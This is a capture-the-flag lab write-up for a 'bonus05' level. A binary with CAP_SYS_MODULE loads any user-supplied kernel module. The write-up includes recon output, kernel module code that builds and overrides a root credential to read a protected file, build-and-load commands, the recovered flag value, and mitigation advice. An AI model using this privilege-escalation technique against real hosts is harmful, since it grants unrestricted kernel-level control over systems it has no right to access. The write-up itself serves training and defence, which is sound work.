# bonus05 — `CAP_SYS_MODULE` module loader → ring-0 code execution, cred override

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/bonus05/rife` — `-rwx--x--x root:root`, world-executable, carries capability **`cap_sys_module=ep`** |
| **What it does** | `finit_module(open(argv[1]), "", 0)` — loads *any* `.ko` we give it into the running kernel |
| **Class** | Over-privileged module loader → arbitrary kernel (ring-0) code execution |
| **Executed as** | the kernel (ring 0); DAC bypassed with an overridden root credential |
| **Credential recovered** | `7oa2eihe3ohohzee5gob2aing` — the final bonus flag (no `bonus06` user exists) |

The bonus05 README hint is:

```
Rife owned the wire. All of it.
```

L. Bob Rife controlled the whole network — the challenge's analogue is total
control of the machine: whoever can load a kernel module owns everything.

## 2. Recon

```
$ cat ~/README
Rife owned the wire. All of it.

$ ls -la /opt/snowcrash/bonus05/
-rwxr-xr-x 1 root root   263 Jun  9  2026 load_rife.sh
-rwx--x--x 1 root root 16376 Jun  9  2026 rife          # world-executable
-rw-r--r-- 1 root root  2132 Jun  9  2026 rife_loader.c # readable source
$ ls ~        # rife_template.c — a kernel-module skeleton to fill in

$ getcap /opt/snowcrash/bonus05/rife
/opt/snowcrash/bonus05/rife cap_sys_module=ep

$ uname -r ; ls -ld /lib/modules/$(uname -r)/build ; which gcc make
6.8.0-124-generic
.../build -> /usr/src/linux-headers-6.8.0-124-generic     # headers present
/usr/bin/gcc /usr/bin/make
```

`rife_loader.c` is the source of `rife`: it `stat`s and `open`s the path in
`argv[1]` and calls `finit_module(fd, "", 0)`. Because the binary holds
`CAP_SYS_MODULE`, the module loads even though we are an unprivileged user.
Loading a module = running our own code in the kernel.

The flag is `/home/flagbonus05/.flag` (dir `0750 flagbonus05`, unreadable by us).

## 3. The bug

`CAP_SYS_MODULE` on a world-executable helper that loads an **attacker-supplied**
`.ko` is equivalent to giving every local user ring-0. The intended "task"
(fill in the `/proc/rife` read callback of `rife_template.c`) is a red herring —
once we can run kernel code, we can read anything on the system.

## 4. Exploit — module that reads the flag with an overridden credential

`finit_module` runs our module's `init` in the context of the `rife` process,
whose fsuid is still `bonus05`, so a direct `filp_open()` of the `0400` flag
returns `-EACCES` (`-13`). The fix is to flip credentials inside the kernel for
the duration of the read:

- `prepare_kernel_cred(NULL)` is **not** usable here — on kernel 6.8 it returns
  `NULL` (hardened against exactly this trick).
- So build the cred by hand: `prepare_creds()`, set `fsuid/uid/euid =
  GLOBAL_ROOT_UID`, set `cap_effective = cap_permitted = CAP_FULL_SET`,
  `override_creds()`, do the read, then `revert_creds()`.

`rifec.c` (full source in this folder) does exactly that and publishes the flag
at `/proc/rifeflag2`:

```c
newc = prepare_creds();
newc->fsuid = newc->uid = newc->euid = GLOBAL_ROOT_UID;
newc->cap_effective = newc->cap_permitted = CAP_FULL_SET;
oldc = override_creds(newc);
f = filp_open("/home/flagbonus05/.flag", O_RDONLY, 0);
kernel_read(f, flagbuf, sizeof(flagbuf)-1, &pos);
revert_creds(oldc);
/* proc_create_single("rifeflag2", 0444, NULL, rifec_show) exposes flagbuf */
```

Build and load:

```bash
mkdir ~/rife_build && cd ~/rife_build
cp <rifec.c> .            # from resources/
printf 'obj-m := rifec.o\n' > Makefile
make -C /lib/modules/$(uname -r)/build M=$(pwd) modules
/opt/snowcrash/bonus05/rife $(pwd)/rifec.ko     # finit_module via CAP_SYS_MODULE
cat /proc/rifeflag2
```

## 5. Proof of execution

```
$ ls -ld /home/flagbonus05            # cannot even enter
drwxr-x--- 2 flagbonus05 flagbonus05 4096 Jun  9  2026 /home/flagbonus05

$ make -C /lib/modules/$(uname -r)/build M=$(pwd) modules
  ... LD [M] rifec.ko
$ /opt/snowcrash/bonus05/rife $(pwd)/rifec.ko
rife: module loaded — cat /proc/rife
$ cat /proc/rifeflag2
7oa2eihe3ohohzee5gob2aing
```

(First attempt with a plain `filp_open` printed `open failed: -13`, confirming
the DAC check runs against the loader's uid; the cred override fixes it.)

This is the last bonus level — `getent passwd bonus06` is empty, so this flag
is the final credential, not another SSH password.

> Cleanup note: the loaded modules cannot be removed afterwards — `rmmod`
> needs `CAP_SYS_MODULE`, which only the `rife` binary holds and it only
> *loads* modules. They persist until the VM reboots. Harmless, but worth
> noting for a clean re-run.

## 6. Root cause and mitigation

- **Root cause:** `CAP_SYS_MODULE` was attached to a helper that loads a
  caller-controlled module. Module loading is unrestricted kernel code
  execution; scoping it to "load the one blessed module" is impossible with a
  raw capability, so this is a full local root primitive.
- **Mitigation:** never grant `CAP_SYS_MODULE` to a user-invokable binary. If a
  specific module must be loadable, require **module signature enforcement**
  (`module.sig_enforce=1`, Secure Boot / lockdown) so only a signed `.ko` is
  accepted, and verify the exact module hash before `finit_module`. Audit the
  host with `getcap -r /` and remove stray capabilities.
